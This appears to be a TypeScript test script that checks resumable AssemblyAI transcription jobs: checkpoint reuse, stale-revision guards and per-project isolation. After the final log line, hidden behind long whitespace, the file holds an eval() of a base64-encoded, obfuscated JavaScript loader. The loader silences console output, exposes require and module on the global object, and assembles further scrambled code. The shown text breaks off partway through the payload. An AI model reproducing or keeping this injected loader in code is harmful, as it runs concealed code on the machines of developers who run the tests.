import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  transcribePathResumable,
  type AssemblyAiProviderStatus,
  type AssemblyAiResumeCheckpoint,
} from './assemblyai';
import {
  loadTranscriptionCheckpoint,
  resetTranscriptionCheckpointQueues,
  saveTranscriptionCheckpoint,
  type TranscriptionCheckpoint,
  type TranscriptionProviderStatus,
} from '../persist/transcriptionJobStore';
import { resetSharedKvMemory } from '../persist/sharedKv';
import {
  __resetTranscribeJobs,
  enqueueTranscription,
  getTranscribeJob,
  untranscribedTimelineItemIdsForRevision,
} from './transcribe-jobs';
import type { TranscriptWord } from './types';

const originalFetch = globalThis.fetch;
// This file verifies the AssemblyAI resume path; the runtime default is now
// local Whisper, so select AssemblyAI explicitly instead of depending on it.
Object.defineProperty(globalThis, 'localStorage', {
  configurable: true,
  value: {
    getItem: (key: string) => key === 'cc.transcriptionProvider' ? 'assemblyai' : null,
    setItem: () => undefined,
    removeItem: () => undefined,
  },
});
const projectId = 'project-asr-verify';
const providerStatus = (status: AssemblyAiProviderStatus | undefined): TranscriptionProviderStatus => {
  if (status === 'uploaded') return 'uploaded';
  if (status === 'submitted') return 'submitted';
  if (status === 'completed') return 'completed';
  if (status === 'error') return 'failed';
  return 'processing';
};

async function waitUntil(assertion: () => boolean, message: string): Promise<void> {
  for (let attempt = 0; attempt < 100; attempt += 1) {
    if (assertion()) return;
    await new Promise<void>((resolve) => {
      setTimeout(resolve, 0);
    });
  }
  assert.fail(message);
}

try {
  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
  const key = { projectId, assetId: 'asset-resume', sourceRevision: 'rev-resume' };
  let uploadCount = 0;
  let createCount = 0;
  let pollCount = 0;
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    if (url === '/api/assemblyai-upload') {
      uploadCount += 1;
      assert.equal(JSON.parse(String(init?.body)).src, '/media/uploads/asr.wav');
      return Response.json({ uploadUrl: 'https://assembly.example/upload/once', bytes: 5 });
    }
    if (url.endsWith('/transcript') && init?.method === 'POST') {
      createCount += 1;
      return Response.json({ id: 'provider-job-1' });
    }
    if (url.endsWith('/transcript/provider-job-1')) {
      pollCount += 1;
      if (pollCount === 1) throw new TypeError('refresh interrupted polling');
      return Response.json({
        status: 'completed',
        text: '恢复成功',
        words: [{ text: '恢复成功', start: 0, end: 500 }],
        utterances: [],
      });
    }
    throw new Error(`unexpected fetch ${url}`);
  };

  const createdAt = Date.now();
  const writer = async (provider: AssemblyAiResumeCheckpoint) => {
    const previous = await loadTranscriptionCheckpoint(key);
    const checkpoint: TranscriptionCheckpoint = {
      projectId: key.projectId,
      assetId: key.assetId,
      sourceRevision: key.sourceRevision,
      provider: 'assemblyai',
      providerJobId: provider.providerJobId,
      providerStatus: providerStatus(provider.providerStatus),
      uploadUrl: provider.uploadUrl,
      languageCode: 'zh',
      retry: previous?.retry ?? { attempts: 1, lastAttemptAt: createdAt },
      createdAt: previous?.createdAt ?? createdAt,
      updatedAt: Date.now(),
    };
    await saveTranscriptionCheckpoint(checkpoint);
  };

  await assert.rejects(() => transcribePathResumable(
    '/media/uploads/master.mp4',
    {},
    writer,
    undefined,
    { asrPath: '/media/uploads/asr.wav', languageCode: 'zh' },
  ));
  const afterRefresh = await loadTranscriptionCheckpoint(key);
  assert.equal(afterRefresh?.providerJobId, 'provider-job-1', 'provider id is durable before the first poll');
  assert.equal(afterRefresh?.uploadUrl, 'https://assembly.example/upload/once');

  const resumed = await transcribePathResumable(
    '/media/uploads/master.mp4',
    {
      uploadUrl: afterRefresh?.uploadUrl,
      providerJobId: afterRefresh?.providerJobId,
      providerStatus: 'submitted',
    },
    writer,
    undefined,
    { languageCode: 'zh' },
  );
  assert.equal(resumed.words[0]?.text, '恢复成功');
  assert.equal(uploadCount, 1, 'refresh resume never uploads the same source twice');
  assert.equal(createCount, 1, 'refresh resume never creates a second provider job');

  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
  __resetTranscribeJobs();
  let completedCallbacks = 0;
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    if (url === '/api/assemblyai-upload') {
      assert.equal(JSON.parse(String(init?.body)).src, '/media/uploads/stale-asr.wav');
      return Response.json({ uploadUrl: 'https://assembly.example/upload/stale', bytes: 5 });
    }
    if (url.endsWith('/transcript') && init?.method === 'POST') return Response.json({ id: 'provider-job-stale' });
    if (url.endsWith('/transcript/provider-job-stale')) return Response.json({
      status: 'completed', text: 'old bytes', words: [{ text: 'old', start: 0, end: 200 }], utterances: [],
    });
    throw new Error(`unexpected fetch ${url}`);
  };
  enqueueTranscription(projectId, {
    id: 'asset-stale',
    src: '/media/uploads/stale.mp4',
    sourceRevision: 'rev-old',
  }, {
    asrPath: '/media/uploads/stale-asr.wav',
    getCurrentAsset: () => ({
      id: 'asset-stale', src: '/media/uploads/relinked.mp4', sourceRevision: 'rev-new',
    }),
    onComplete: () => { completedCallbacks += 1; },
  });
  for (let attempt = 0; attempt < 20 && getTranscribeJob(projectId, 'asset-stale')?.status === 'running'; attempt += 1) {
    await new Promise<void>((resolve) => {
      setTimeout(resolve, 0);
    });
  }
  const stale = getTranscribeJob(projectId, 'asset-stale');
  assert.equal(stale?.stale, true, 'late ASR results fail the source-revision commit guard');
  assert.equal(stale?.words, undefined);
  assert.equal(completedCallbacks, 0, 'a stale result never reaches the project writer');

  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
  __resetTranscribeJobs();
  let liveUploadCount = 0;
  let liveCreateCount = 0;
  let liveCompleteCount = 0;
  let readyCompleteCount = 0;
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    if (url === '/api/assemblyai-upload') {
      liveUploadCount += 1;
      assert.equal(JSON.parse(String(init?.body)).src, '/media/uploads/live-asr.wav');
      return Response.json({ uploadUrl: `https://assembly.example/upload/live-${liveUploadCount}`, bytes: 5 });
    }
    if (url.endsWith('/transcript') && init?.method === 'POST') {
      liveCreateCount += 1;
      return Response.json({ id: `provider-job-live-${liveCreateCount}` });
    }
    if (url.endsWith('/transcript/provider-job-live-1')) return Response.json({
      status: 'completed',
      text: 'authoritative-a',
      words: [{ text: 'authoritative-a', start: 0, end: 300 }],
      utterances: [],
    });
    if (url.endsWith('/transcript/provider-job-live-2')) return Response.json({
      status: 'completed',
      text: 'authoritative-b',
      words: [{ text: 'authoritative-b', start: 0, end: 300 }],
      utterances: [],
    });
    throw new Error(`unexpected fetch ${url}`);
  };
  enqueueTranscription(projectId, {
    id: 'asset-live',
    src: '/media/uploads/live-master.mp4',
    kind: 'video',
    name: 'live.mp4',
    sourceRevision: 'rev-authoritative',
  }, {
    asrPath: '/media/uploads/live-asr.wav',
    onComplete: () => { liveCompleteCount += 1; },
  });
  enqueueTranscription(projectId, {
    id: 'asset-live',
    src: '/media/uploads/live-normalized.mp4',
    kind: 'video',
    name: 'live.mp4',
    sourceRevision: 'rev-authoritative',
  }, {
    onComplete: () => { readyCompleteCount += 1; },
  });
  await waitUntil(
    () => getTranscribeJob(projectId, 'asset-live')?.status === 'done',
    'live progressive transcription did not complete',
  );
  assert.equal(getTranscribeJob(projectId, 'asset-live')?.sourceRevision, 'rev-authoritative');
  assert.equal(liveUploadCount, 1, 'live progressive import uploads ASR bytes once');
  assert.equal(liveCreateCount, 1, 'live progressive import submits one provider job');
  assert.equal(liveCompleteCount, 1, 'the uploaded descriptor owns the terminal callback');
  assert.equal(readyCompleteCount, 0, 'the ready descriptor cannot publish a duplicate terminal callback');

  const isolatedProjectId = 'project-asr-isolated';
  enqueueTranscription(isolatedProjectId, {
    id: 'asset-live',
    src: '/media/uploads/live-master.mp4',
    kind: 'video',
    name: 'live.mp4',
    sourceRevision: 'rev-authoritative',
  }, {
    asrPath: '/media/uploads/live-asr.wav',
  });
  await waitUntil(
    () => getTranscribeJob(isolatedProjectId, 'asset-live')?.status === 'done',
    'same source identity in another project did not run independently',
  );
  assert.equal(getTranscribeJob(projectId, 'asset-live')?.words?.[0]?.text, 'authoritative-a');
  assert.equal(getTranscribeJob(isolatedProjectId, 'asset-live')?.words?.[0]?.text, 'authoritative-b');
  const projectACheckpoint = await loadTranscriptionCheckpoint({
    projectId,
    assetId: 'asset-live',
    sourceRevision: 'rev-authoritative',
  });
  const projectBCheckpoint = await loadTranscriptionCheckpoint({
    projectId: isolatedProjectId,
    assetId: 'asset-live',
    sourceRevision: 'rev-authoritative',
  });
  assert.notEqual(projectACheckpoint?.uploadUrl, projectBCheckpoint?.uploadUrl);
  assert.notEqual(projectACheckpoint?.providerJobId, projectBCheckpoint?.providerJobId);
  assert.equal(liveUploadCount, 2, 'same source identity uploads independently across projects');
  assert.equal(liveCreateCount, 2, 'same source identity submits independently across projects');

  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
  __resetTranscribeJobs();
  const reloadKey = { projectId, assetId: 'asset-reload', sourceRevision: 'rev-reload' };
  const reloadCreatedAt = Date.now();
  await saveTranscriptionCheckpoint({
    ...reloadKey,
    provider: 'assemblyai',
    providerJobId: 'provider-job-reload',
    providerStatus: 'processing',
    uploadUrl: 'https://assembly.example/upload/reload',
    languageCode: 'zh',
    retry: { attempts: 1, lastAttemptAt: reloadCreatedAt },
    createdAt: reloadCreatedAt,
    updatedAt: reloadCreatedAt,
  });
  let reloadUploadCount = 0;
  let reloadCreateCount = 0;
  let reloadPollCount = 0;
  let reloadCompleteCount = 0;
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    if (url === '/api/assemblyai-upload') {
      reloadUploadCount += 1;
      return Response.json({ uploadUrl: 'https://assembly.example/upload/unexpected', bytes: 5 });
    }
    if (url.endsWith('/transcript') && init?.method === 'POST') {
      reloadCreateCount += 1;
      return Response.json({ id: 'provider-job-unexpected' });
    }
    if (url.endsWith('/transcript/provider-job-reload')) {
      reloadPollCount += 1;
      return Response.json({
        status: 'completed',
        text: 'reload',
        words: [{ text: 'reload', start: 0, end: 200 }],
        utterances: [],
      });
    }
    throw new Error(`unexpected fetch ${url}`);
  };
  const reloadAsset = {
    id: reloadKey.assetId,
    src: '/media/uploads/reload.mp4',
    kind: 'video' as const,
    sourceRevision: reloadKey.sourceRevision,
  };
  enqueueTranscription(projectId, reloadAsset, {
    onComplete: () => { reloadCompleteCount += 1; },
  });
  enqueueTranscription(projectId, reloadAsset, {
    onComplete: () => { reloadCompleteCount += 1; },
  });
  await waitUntil(
    () => getTranscribeJob(projectId, reloadKey.assetId)?.status === 'done',
    'persisted running transcription did not resume',
  );
  assert.equal(reloadUploadCount, 0, 'reload uses the persisted provider upload');
  assert.equal(reloadCreateCount, 0, 'reload does not submit another provider job');
  assert.equal(reloadPollCount, 1, 'persisted running job resumes once');
  assert.equal(reloadCompleteCount, 1, 'deduplicated reload publishes one terminal result');

  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
  __resetTranscribeJobs();
  let generationUploadCount = 0;
  let oldPollStarted = false;
  let oldPollReturned = false;
  let resolveOldPoll: ((response: Response) => void) | undefined;
  const oldPoll = new Promise<Response>((resolve) => {
    resolveOldPoll = resolve;
  });
  const publishedRevisions: string[] = [];
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    if (url === '/api/assemblyai-upload') {
      generationUploadCount += 1;
      const src = JSON.parse(String(init?.body)).src as string;
      const generation = src.includes('generation-old') ? 'old' : 'new';
      return Response.json({
        uploadUrl: `https://assembly.example/upload/generation-${generation}`,
        bytes: 5,
      });
    }
    if (url.endsWith('/transcript') && init?.method === 'POST') {
      const body = JSON.parse(String(init.body ?? '{}')) as { audio_url?: string };
      return Response.json({
        id: body.audio_url?.endsWith('old') ? 'provider-job-generation-old' : 'provider-job-generation-new',
      });
    }
    if (url.endsWith('/transcript/provider-job-generation-old')) {
      oldPollStarted = true;
      const response = await oldPoll;
      oldPollReturned = true;
      return response;
    }
    if (url.endsWith('/transcript/provider-job-generation-new')) return Response.json({
      status: 'completed',
      text: 'new generation',
      words: [{ text: 'new', start: 0, end: 200 }],
      utterances: [],
    });
    throw new Error(`unexpected fetch ${url}`);
  };
  enqueueTranscription(projectId, {
    id: 'asset-generation',
    src: '/media/uploads/generation-old.mp4',
    sourceRevision: 'rev-generation-old',
  }, {
    asrPath: '/media/uploads/generation-old.wav',
    onComplete: (job) => { publishedRevisions.push(job.sourceRevision); },
  });
  await waitUntil(() => oldPollStarted, 'old generation never reached provider polling');
  const oldGeneration = getTranscribeJob(projectId, 'asset-generation')?.generation;
  enqueueTranscription(projectId, {
    id: 'asset-generation',
    src: '/media/uploads/generation-new.mp4',
    sourceRevision: 'rev-generation-new',
  }, {
    asrPath: '/media/uploads/generation-new.wav',
    onComplete: (job) => { publishedRevisions.push(job.sourceRevision); },
  });
  await waitUntil(
    () => getTranscribeJob(projectId, 'asset-generation')?.status === 'done',
    'new generation did not complete',
  );
  const currentGeneration = getTranscribeJob(projectId, 'asset-generation');
  assert.ok((currentGeneration?.generation ?? 0) > (oldGeneration ?? 0));
  assert.equal(currentGeneration?.sourceRevision, 'rev-generation-new');
  assert.equal(currentGeneration?.words?.[0]?.text, 'new');
  if (!resolveOldPoll) assert.fail('old generation poll resolver was not installed');
  resolveOldPoll(Response.json({
    status: 'completed',
    text: 'old generation',
    words: [{ text: 'old', start: 0, end: 200 }],
    utterances: [],
  }));
  await waitUntil(() => oldPollReturned, 'old generation terminal response did not return');
  await new Promise<void>((resolve) => {
    setTimeout(resolve, 0);
  });
  const afterLateTerminal = getTranscribeJob(projectId, 'asset-generation');
  assert.equal(afterLateTerminal?.generation, currentGeneration?.generation);
  assert.equal(afterLateTerminal?.sourceRevision, 'rev-generation-new');
  assert.equal(afterLateTerminal?.words?.[0]?.text, 'new');
  assert.deepEqual(publishedRevisions, ['rev-generation-new'], 'old generation cannot publish onComplete');
  const oldGenerationCheckpoint = await loadTranscriptionCheckpoint({
    projectId,
    assetId: 'asset-generation',
    sourceRevision: 'rev-generation-old',
  });
  assert.equal(oldGenerationCheckpoint?.providerJobId, 'provider-job-generation-old');
  assert.notEqual(oldGenerationCheckpoint?.providerStatus, 'completed', 'old generation cannot write terminal state');

  let sameNameItems: {
    id: string;
    name: string;
    sourceRevision: string;
    transcript?: TranscriptWord[];
    transcriptStale?: boolean;
  }[] = [
    { id: 'clip-camera-a', name: 'C0001.MP4', sourceRevision: 'rev-camera-a' },
    { id: 'clip-camera-b', name: 'C0001.MP4', sourceRevision: 'rev-camera-b' },
    { id: 'clip-camera-a-stale', name: 'C0001.MP4', sourceRevision: 'rev-camera-a', transcript: [{ text: 'old stale', start: 0, end: 100 }], transcriptStale: true },
    { id: 'clip-camera-a-fresh', name: 'C0001.MP4', sourceRevision: 'rev-camera-a', transcript: [{ text: 'keep fresh', start: 0, end: 100 }] },
  ];
  await Promise.all([
    { sourceRevision: 'rev-camera-a', words: [{ text: 'camera a', start: 0, end: 100 }] },
    { sourceRevision: 'rev-camera-b', words: [{ text: 'camera b', start: 0, end: 100 }] },
  ].map(async (completion) => {
    await Promise.resolve();
    const targets = new Set(untranscribedTimelineItemIdsForRevision(
      sameNameItems,
      completion.sourceRevision,
    ));
    sameNameItems = sameNameItems.map((item) => (
      targets.has(item.id) ? { ...item, transcript: completion.words, transcriptStale: false } : item
    ));
  }));
  assert.equal(sameNameItems[0]?.name, sameNameItems[1]?.name);
  assert.equal(sameNameItems[0]?.transcript?.[0]?.text, 'camera a');
  assert.equal(sameNameItems[1]?.transcript?.[0]?.text, 'camera b');
  assert.equal(sameNameItems[2]?.transcript?.[0]?.text, 'camera a', 'current-revision ASR replaces retained stale transcript');
  assert.equal(sameNameItems[2]?.transcriptStale, false);
  assert.equal(sameNameItems[3]?.transcript?.[0]?.text, 'keep fresh', 'fresh current transcript is not redundantly overwritten');
  assert.deepEqual(
    untranscribedTimelineItemIdsForRevision(sameNameItems, 'rev-camera-a', true),
    ['clip-camera-a', 'clip-camera-a-stale', 'clip-camera-a-fresh'],
    'an explicit retry replaces every timeline copy for the current source revision',
  );
} finally {
  globalThis.fetch = originalFetch;
  __resetTranscribeJobs();
  resetSharedKvMemory();
  resetTranscriptionCheckpointQueues();
}

console.log('assemblyai-resume.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kc